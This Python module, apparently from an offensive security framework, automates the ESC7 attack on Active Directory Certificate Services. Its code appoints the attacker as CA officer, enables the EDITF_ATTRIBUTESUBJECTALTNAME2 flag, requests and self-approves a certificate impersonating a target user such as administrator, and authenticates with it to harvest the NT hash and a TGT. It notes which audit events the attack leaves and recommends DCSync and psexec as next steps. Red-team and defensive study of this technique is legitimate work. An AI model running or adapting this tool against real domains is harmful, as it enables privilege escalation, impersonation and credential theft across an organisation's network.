"""
winxploit.modules.ad.adcs.esc7 - ESC7: ManageCA / ManageCertificates
======================================================================

Exploits **ESC7** -- a CA permission misconfiguration where a
low-privileged user has ``ManageCA`` or ``ManageCertificates``
permissions on the Certificate Authority.

**Vulnerability conditions**:

1. The attacker has ``ManageCA`` permission on the CA (can modify CA
   configuration, including enabling EDITF_ATTRIBUTESUBJECTALTNAME2).
2. OR the attacker has ``ManageCertificates`` permission (can approve
   pending certificate requests, a.k.a. "CA Officer").

**Attack flow (ManageCA)**:

1. Use ManageCA to add the attacker as a CA officer.
2. Enable ``EDITF_ATTRIBUTESUBJECTALTNAME2`` on the CA.
3. Request a certificate with a SAN for the target user.
4. If request is pending, use officer privileges to approve it.
5. Authenticate with the certificate.

**Attack flow (ManageCertificates)**:

1. Submit a certificate request that would normally be denied or pended.
2. Use ManageCertificates to approve the pending request.
3. Retrieve and use the approved certificate.

**OPSEC Considerations**:

- CA configuration changes generate Event ID 4890.
- Officer appointment generates audit events.
- OPSEC rating: HIGH due to CA configuration modification.

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import contextlib
import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.modules.ad.adcs.certipy_wrapper import CertipyWrapper
from winxploit.utils.locale import sanitize_command_arg

# Regex to extract request ID from Certipy output
_RE_REQUEST_ID = re.compile(r"Request\s+ID\s+(?:is\s+)?(\d+)", re.IGNORECASE)


class ESC7Module(BaseModule):
    """Exploit ESC7: abuse ManageCA or ManageCertificates permissions to
    enable EDITF flag, approve pending requests, and obtain certificates.

    Typical usage::

        use ad/adcs/esc7
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME ca_manager
        set PASSWORD Summer2024!
        set CA_NAME corp-CA
        set TARGET_USER administrator@corp.local
        set ATTACK_MODE MANAGE_CA
        run
    """

    name = "ad/adcs/esc7"
    description = (
        "ESC7 -- abuse ManageCA/ManageCertificates permissions to modify "
        "CA configuration and approve certificate requests"
    )
    authors = [
        "Will Schroeder (Certified Pre-Owned)",
        "Lee Christensen (Certified Pre-Owned)",
        "Oliver Lyak (Certipy)",
        "Hackchive Labs",
    ]
    references = [
        "https://posts.specterops.io/certified-pre-owned-d95910965cd2",
        "https://github.com/ly4k/Certipy",
        "https://attack.mitre.org/techniques/T1649/",
    ]
    mitre_attack = ["T1649"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "CA configuration change events (Event ID 4890)",
        "CA officer appointment audit events",
        "Certificate request approval events",
        "PKINIT Kerberos authentication events",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = True

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username with ManageCA/ManageCertificates",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="CA_NAME",
            description="Certificate Authority name",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TARGET_USER",
            description="Target user UPN to impersonate",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TEMPLATE_NAME",
            description="Template to use for the request",
            option_type=OptionType.STRING,
            required=True,
            default="SubCA",
        )
        self.register_option(
            name="ATTACK_MODE",
            description="ManageCA (modify config) or MANAGE_CERTS (approve requests)",
            option_type=OptionType.ENUM,
            required=True,
            default="MANAGE_CA",
            choices=["MANAGE_CA", "MANAGE_CERTS"],
        )
        self.register_option(
            name="LDAP_SCHEME",
            description="LDAP scheme",
            option_type=OptionType.ENUM,
            required=True,
            default="ldaps",
            choices=["ldap", "ldaps"],
        )

    async def check(self, session: Any) -> CheckResult:
        """Check if the user has ManageCA or ManageCertificates permissions."""
        wrapper = self._build_wrapper()

        try:
            find_result = await wrapper.find(
                session,
                vulnerable=True,
                json_output=True,
                stdout_output=True,
                scheme=self.get_option("LDAP_SCHEME"),
            )

            ca_name = self.get_option("CA_NAME")
            for ca in find_result.cas:
                if ca.ca_name.lower() == ca_name.lower():
                    if any("ESC7" in v.upper() for v in ca.vulnerabilities):
                        return CheckResult.likely_vulnerable(
                            confidence=0.90,
                            details=(
                                f"CA '{ca_name}' is vulnerable to ESC7: "
                                f"ManageCA/ManageCertificates permissions misconfigured"
                            ),
                        )

            return CheckResult.not_vulnerable(
                details=f"No ESC7 indicators found for CA '{ca_name}'",
            )
        except Exception as exc:
            return CheckResult(
                vulnerable=False, confidence=0.0, details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Exploit ESC7 via ManageCA or ManageCertificates."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        artifacts: list[Artifact] = []

        ca_name = self.get_option("CA_NAME")
        target_user = self.get_option("TARGET_USER")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        template_name = self.get_option("TEMPLATE_NAME")
        attack_mode = self.get_option("ATTACK_MODE")
        scheme = self.get_option("LDAP_SCHEME")

        output_lines.append("=" * 72)
        output_lines.append(f"  ESC7 -- {attack_mode} Exploitation")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:     {self.get_option('RHOST')}")
        output_lines.append(f"  Domain:        {domain}")
        output_lines.append(f"  CA:            {ca_name}")
        output_lines.append(f"  Attack mode:   {attack_mode}")
        output_lines.append(f"  Target user:   {target_user}")
        output_lines.append("")

        wrapper = self._build_wrapper()
        flag_enabled = False

        try:
            if attack_mode == "MANAGE_CA":
                # ------------------------------------------------------------------
                # ManageCA path: add officer + enable EDITF + request
                # ------------------------------------------------------------------
                output_lines.append(
                    "[*] Step 1: Adding ourselves as CA officer ..."
                )
                officer_ok, officer_out = await wrapper.ca_add_officer(
                    session, ca=ca_name, officer=f"{domain}\\{username}",
                )
                if officer_ok:
                    output_lines.append("[+] Successfully added as CA officer")
                else:
                    output_lines.append("[!] Could not add as officer (may already be)")
                output_lines.append("")

                output_lines.append(
                    "[*] Step 2: Enabling EDITF_ATTRIBUTESUBJECTALTNAME2 ..."
                )
                flag_ok, flag_out = await wrapper.ca_enable_flag(
                    session, ca=ca_name,
                )
                if flag_ok:
                    output_lines.append("[+] EDITF flag enabled!")
                    flag_enabled = True
                else:
                    output_lines.append("[-] Failed to enable EDITF flag")
                output_lines.append("")

                # Request certificate with target SAN
                output_lines.append(
                    "[*] Step 3: Requesting certificate with target SAN ..."
                )
                req_result = await wrapper.req(
                    session,
                    ca=ca_name,
                    template=template_name,
                    upn=target_user,
                    scheme=scheme,
                )

                # If request failed/pending, try approving it
                if not req_result.success:
                    request_id = self._extract_request_id(req_result.raw_output)
                    if request_id:
                        output_lines.append(
                            f"[*]   Request pending (ID: {request_id}), approving ..."
                        )
                        approve_ok, _ = await wrapper.ca_issue_request(
                            session, ca=ca_name, request_id=request_id,
                        )
                        if approve_ok:
                            output_lines.append("[+]   Request approved!")
                            # Retrieve the certificate
                            req_result = await wrapper.req(
                                session,
                                ca=ca_name,
                                template=template_name,
                                retrieve=request_id,
                                scheme=scheme,
                            )

            else:
                # ------------------------------------------------------------------
                # ManageCertificates path: request + approve pending
                # ------------------------------------------------------------------
                output_lines.append(
                    "[*] Step 1: Submitting certificate request ..."
                )
                req_result = await wrapper.req(
                    session,
                    ca=ca_name,
                    template=template_name,
                    upn=target_user,
                    scheme=scheme,
                )

                if not req_result.success:
                    request_id = self._extract_request_id(req_result.raw_output)
                    if request_id:
                        output_lines.append(
                            f"[*] Step 2: Approving pending request ID {request_id} ..."
                        )
                        approve_ok, _ = await wrapper.ca_issue_request(
                            session, ca=ca_name, request_id=request_id,
                        )
                        if approve_ok:
                            output_lines.append("[+] Request approved!")
                            output_lines.append("[*] Step 3: Retrieving certificate ...")
                            req_result = await wrapper.req(
                                session,
                                ca=ca_name,
                                template=template_name,
                                retrieve=request_id,
                                scheme=scheme,
                            )

            # ------------------------------------------------------------------
            # Authenticate
            # ------------------------------------------------------------------
            if req_result.success and req_result.pfx_path:
                output_lines.append(f"[+] Certificate obtained: {req_result.pfx_path}")
                artifacts.append(Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=req_result.pfx_path,
                    action=ArtifactAction.CREATED,
                    description=f"ESC7 certificate for {target_user}",
                ))
                output_lines.append("")

                output_lines.append("[*] Authenticating via PKINIT ...")
                auth_result = await wrapper.auth(
                    session,
                    pfx=req_result.pfx_path,
                    domain=domain,
                    dc_ip=self.get_option("RHOST"),
                )
                if auth_result.success and auth_result.nt_hash:
                    output_lines.append(f"[+] NT hash: {auth_result.nt_hash}")
                    credentials.append(CredentialInfo(
                        cred_type="ntlm_hash",
                        domain=domain,
                        username=auth_result.username or target_user,
                        value=auth_result.nt_hash,
                        source=f"ESC7 {attack_mode} on CA '{ca_name}'",
                    ))
                    if auth_result.ccache_path:
                        artifacts.append(Artifact(
                            artifact_type=ArtifactType.FILE,
                            path=auth_result.ccache_path,
                            action=ArtifactAction.CREATED,
                            description=f"TGT for {target_user}",
                        ))
                else:
                    output_lines.append("[-] PKINIT failed")
            else:
                output_lines.append("[-] Certificate request ultimately failed")

            # Cleanup: disable EDITF if we enabled it
            if flag_enabled:
                output_lines.append("")
                output_lines.append("[*] Cleanup: Disabling EDITF flag ...")
                disable_ok, _ = await wrapper.ca_disable_flag(session, ca=ca_name)
                if disable_ok:
                    output_lines.append("[+] EDITF flag disabled")
                    flag_enabled = False
                else:
                    output_lines.append(
                        "[!] WARNING: Failed to disable EDITF flag! Manual cleanup required."
                    )

            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  ESC7 RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Attack mode:   {attack_mode}")
            output_lines.append(
                f"  Certificate:   {'Obtained' if req_result.success else 'Failed'}"
            )
            output_lines.append("=" * 72)

        except Exception as exc:
            # Best-effort cleanup
            if flag_enabled:
                with contextlib.suppress(Exception):
                    await wrapper.ca_disable_flag(session, ca=ca_name)
            return ModuleResult.failure(
                error=f"ESC7 exploitation failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "esc_variant": "ESC7",
                "attack_mode": attack_mode,
                "ca_name": ca_name,
                "target_user": target_user,
                "certificate_obtained": req_result.success,
            },
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1649"],
            next_recommended=["credential/kerberos/dcsync", "lateral/psexec"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Disable EDITF flag if it was enabled."""
        wrapper = self._build_wrapper()
        ca_name = self.get_option("CA_NAME")
        try:
            ok, _ = await wrapper.ca_disable_flag(session, ca=ca_name)
            return ok
        except Exception:
            return False

    @staticmethod
    def _extract_request_id(output: str) -> int | None:
        """Extract a request ID from Certipy output."""
        match = _RE_REQUEST_ID.search(output)
        if match:
            return int(match.group(1))
        return None

    def _build_wrapper(self) -> CertipyWrapper:
        """Construct a CertipyWrapper with input validation."""
        target = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")

        sanitize_command_arg(target)
        sanitize_command_arg(domain)
        sanitize_command_arg(username)
        if password:
            sanitize_command_arg(password)
        if ntlm_hash:
            sanitize_command_arg(ntlm_hash)

        return CertipyWrapper(
            target=target,
            domain=domain,
            username=username,
            password=password,
            ntlm_hash=ntlm_hash,
        )
